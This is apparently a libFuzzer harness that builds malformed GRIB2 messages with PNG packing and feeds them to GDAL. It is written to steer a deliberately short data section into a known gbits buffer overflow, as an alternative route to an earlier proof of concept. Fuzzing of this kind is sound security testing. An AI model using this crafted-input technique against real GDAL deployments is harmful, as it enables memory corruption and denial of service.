#include <cstdint>
#include <cstddef>
#include <cstdio>
#include <cstdlib>
#include <cstring>

#include "gdal.h"
#include "cpl_conv.h"
#include "cpl_error.h"
#include "cpl_vsi.h"

// Route H3: drive a GRIB2 message with Section 5 DRT 5.40/5.41 (PNG packing)
// into GDALOpenEx so that g2_getfld -> g2_unpack7 -> pngunpack -> gbits sees
// a template-derived ndpts/nbits that is NOT bounded by the actual Section 7
// (short/malformed PNG blob) buffer length.
//
// Unlike the recorded PoC (which exercises the simple-packing path, idrsnum==0),
// this builds the PNG dialect: idrsnum is carved to 40 or 41 and Section 7
// carries a (short) PNG blob whose declared data-point count comes from the
// fuzzed Section 3 grid definition. This opens the pngunpack route into the
// shared gbits buffer-overflow root cause.

static void put_u32(unsigned char *p, uint32_t v)
{
    p[0] = (unsigned char)((v >> 24) & 0xFF);
    p[1] = (unsigned char)((v >> 16) & 0xFF);
    p[2] = (unsigned char)((v >> 8) & 0xFF);
    p[3] = (unsigned char)(v & 0xFF);
}

static void put_u16(unsigned char *p, uint16_t v)
{
    p[0] = (unsigned char)((v >> 8) & 0xFF);
    p[1] = (unsigned char)(v & 0xFF);
}

extern "C" int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size)
{
    static bool init = false;
    if (!init)
    {
        GDALAllRegister();
        init = true;
    }

    // Carve control fields from the head of the fuzz input; remainder is the
    // Section 7 PNG payload (short / malformed on purpose).
    if (size < 16)
        return 0;

    // Fuzzer owns: number of grid points (ndpts), nx, ny, bits-per-value,
    // and which PNG DRT (40 or 41).
    uint32_t ndpts = ((uint32_t)data[0] << 24) | ((uint32_t)data[1] << 16) |
                     ((uint32_t)data[2] << 8) | (uint32_t)data[3];
    uint16_t nx = (uint16_t)(((uint16_t)data[4] << 8) | data[5]);
    uint16_t ny = (uint16_t)(((uint16_t)data[6] << 8) | data[7]);
    uint8_t nbits = data[8];                 // DRS idrstmpl[3] bits-per-value
    uint8_t drtsel = data[9];                // selects 40 vs 41

    const uint8_t *payload = data + 16;
    size_t payloadLen = size - 16;

    // Keep ndpts within a sanity ceiling so the allocation inside the library
    // does not itself OOM the harness, but still large enough to overrun a
    // short Section 7. The whole point is that it is NOT bounded by payloadLen.
    if (ndpts > 0x00100000u) ndpts = 0x00100000u;

    uint16_t idrsnum = (drtsel & 1) ? 41 : 40;

    // ---- Build the GRIB2 message in memory ----
    //
    // Section 0 : 16 bytes  "GRIB" .. edition 2 .. total length
    // Section 1 : identification (21 bytes, template-less, minimal)
    // Section 3 : grid definition (GDT 3.0, lat/lon, 72 bytes)
    // Section 4 : product definition (PDT 4.0, 34 bytes)
    // Section 5 : data representation (DRT 5.40/5.41, PNG), 21 bytes
    // Section 6 : bitmap indicator "no bitmap" (6 bytes)
    // Section 7 : data section header + PNG payload
    // Section 8 : "7777"

    // Section 3 (GDT 3.0): fixed 72-byte layout for lat/lon grid.
    const uint32_t sec3Len = 72;
    unsigned char sec3[72];
    memset(sec3, 0, sizeof(sec3));
    put_u32(sec3 + 0, sec3Len);
    sec3[4] = 3;                     // section number
    sec3[5] = 0;                     // source of grid definition
    put_u32(sec3 + 6, ndpts);        // number of data points (controls gbits n)
    sec3[10] = 0;                    // octets for optional list
    sec3[11] = 0;                    // interpretation
    put_u16(sec3 + 12, 0);           // grid definition template number = 0
    // shape of earth etc left zero-ish; Nx/Ny from fuzzer
    put_u32(sec3 + 30, nx);          // Ni
    put_u32(sec3 + 34, ny);          // Nj

    // Section 4 (PDT 4.0), minimal 34-byte layout.
    const uint32_t sec4Len = 34;
    unsigned char sec4[34];
    memset(sec4, 0, sizeof(sec4));
    put_u32(sec4 + 0, sec4Len);
    sec4[4] = 4;                     // section number
    put_u16(sec4 + 5, 0);            // number of coordinate values
    put_u16(sec4 + 7, 0);            // product definition template number = 0

    // Section 5 (DRT 5.40 / 5.41 PNG). idrstmpl layout for PNG (template 5.41):
    //   [0] reference value (IEEE float, 4 bytes)
    //   [1] binary scale factor (2 bytes, signed)
    //   [2] decimal scale factor (2 bytes, signed)
    //   [3] number of bits (1 byte)
    //   [4] type of original field values (1 byte)
    // Section header: length(4) secnum(1) numpts(4) drtnum(2) then template.
    const uint32_t sec5Len = 21;
    unsigned char sec5[21];
    memset(sec5, 0, sizeof(sec5));
    put_u32(sec5 + 0, sec5Len);
    sec5[4] = 5;                     // section number
    put_u32(sec5 + 5, ndpts);        // number of data points
    put_u16(sec5 + 9, idrsnum);      // data representation template number
    // template 5.41 content starts at octet 11 (index 11):
    put_u32(sec5 + 11, 0);           // reference value (0.0f)
    put_u16(sec5 + 15, 0);           // binary scale factor
    put_u16(sec5 + 17, 0);           // decimal scale factor
    sec5[19] = nbits;                // number of bits per value
    sec5[20] = 0;                    // type of original values

    // Section 6: bitmap indicator = 255 (no bitmap).
    const uint32_t sec6Len = 6;
    unsigned char sec6[6];
    memset(sec6, 0, sizeof(sec6));
    put_u32(sec6 + 0, sec6Len);
    sec6[4] = 6;                     // section number
    sec6[5] = 255;                   // no bitmap present

    // Section 7: header(5) + PNG payload. Intentionally short relative to ndpts.
    uint32_t sec7Len = (uint32_t)(5 + payloadLen);
    unsigned char sec7hdr[5];
    put_u32(sec7hdr + 0, sec7Len);
    sec7hdr[4] = 7;                  // section number

    // Section 1 (identification), 21 bytes minimal.
    const uint32_t sec1Len = 21;
    unsigned char sec1[21];
    memset(sec1, 0, sizeof(sec1));
    put_u32(sec1 + 0, sec1Len);
    sec1[4] = 1;                     // section number
    put_u16(sec1 + 5, 0);           // originating center
    put_u16(sec1 + 7, 0);           // sub center
    sec1[9] = 2;                    // master tables version
    sec1[10] = 0;                   // local tables version
    sec1[11] = 0;                   // significance of ref time
    put_u16(sec1 + 12, 2024);      // year
    sec1[14] = 1;                   // month
    sec1[15] = 1;                   // day
    sec1[16] = 0;                   // hour
    sec1[17] = 0;                   // minute
    sec1[18] = 0;                   // second
    sec1[19] = 0;                   // production status
    sec1[20] = 1;                   // type of data

    // Section 8: "7777"
    const unsigned char sec8[4] = { '7', '7', '7', '7' };

    // Compute total length.
    uint32_t totalLen = 16 + sec1Len + sec3Len + sec4Len + sec5Len +
                        sec6Len + sec7Len + 4;

    unsigned char *msg = (unsigned char *)malloc(totalLen);
    if (!msg)
        return 0;

    size_t off = 0;

    // Section 0
    msg[0] = 'G'; msg[1] = 'R'; msg[2] = 'I'; msg[3] = 'B';
    msg[4] = 0; msg[5] = 0;          // reserved
    msg[6] = 0;                      // discipline
    msg[7] = 2;                      // edition number
    put_u32(msg + 8, 0);            // total length high word = 0
    put_u32(msg + 12, totalLen);    // total length low word
    off = 16;

    memcpy(msg + off, sec1, sec1Len); off += sec1Len;
    memcpy(msg + off, sec3, sec3Len); off += sec3Len;
    memcpy(msg + off, sec4, sec4Len); off += sec4Len;
    memcpy(msg + off, sec5, sec5Len); off += sec5Len;
    memcpy(msg + off, sec6, sec6Len); off += sec6Len;
    memcpy(msg + off, sec7hdr, 5);    off += 5;
    if (payloadLen) { memcpy(msg + off, payload, payloadLen); off += payloadLen; }
    memcpy(msg + off, sec8, 4);       off += 4;

    // ---- Feed through the real public API: GDALOpenEx on an in-memory file ----
    const char *fname = "/vsimem/grib_png_h3.grib2";
    VSILFILE *fp = VSIFileFromMemBuffer(fname, msg, totalLen, FALSE);
    if (!fp)
    {
        free(msg);
        return 0;
    }
    VSIFCloseL(fp);

    CPLPushErrorHandler(CPLQuietErrorHandler);
    GDALDatasetH hDS = GDALOpenEx(fname, GDAL_OF_RASTER, nullptr, nullptr, nullptr);
    if (hDS)
    {
        // Drive the band read path too (GRIBRasterBand::LoadData) so later
        // subgrids/bands go through the same pngunpack route.
        int nBands = GDALGetRasterCount(hDS);
        for (int b = 1; b <= nBands && b <= 4; ++b)
        {
            GDALRasterBandH hB = GDALGetRasterBand(hDS, b);
            if (!hB) continue;
            int nXSize = GDALGetRasterBandXSize(hB);
            int nYSize = GDALGetRasterBandYSize(hB);
            if (nXSize > 0 && nYSize > 0 &&
                (int64_t)nXSize * nYSize <= 1 << 20)
            {
                size_t n = (size_t)nXSize * (size_t)nYSize;
                double *buf = (double *)VSIMalloc(n * sizeof(double));
                if (buf)
                {
                    GDALRasterIO(hB, GF_Read, 0, 0, nXSize, nYSize,
                                 buf, nXSize, nYSize, GDT_Float64, 0, 0);
                    VSIFree(buf);
                }
            }
        }
        GDALClose(hDS);
    }
    CPLPopErrorHandler();

    VSIUnlink(fname);
    free(msg);
    return 0;
}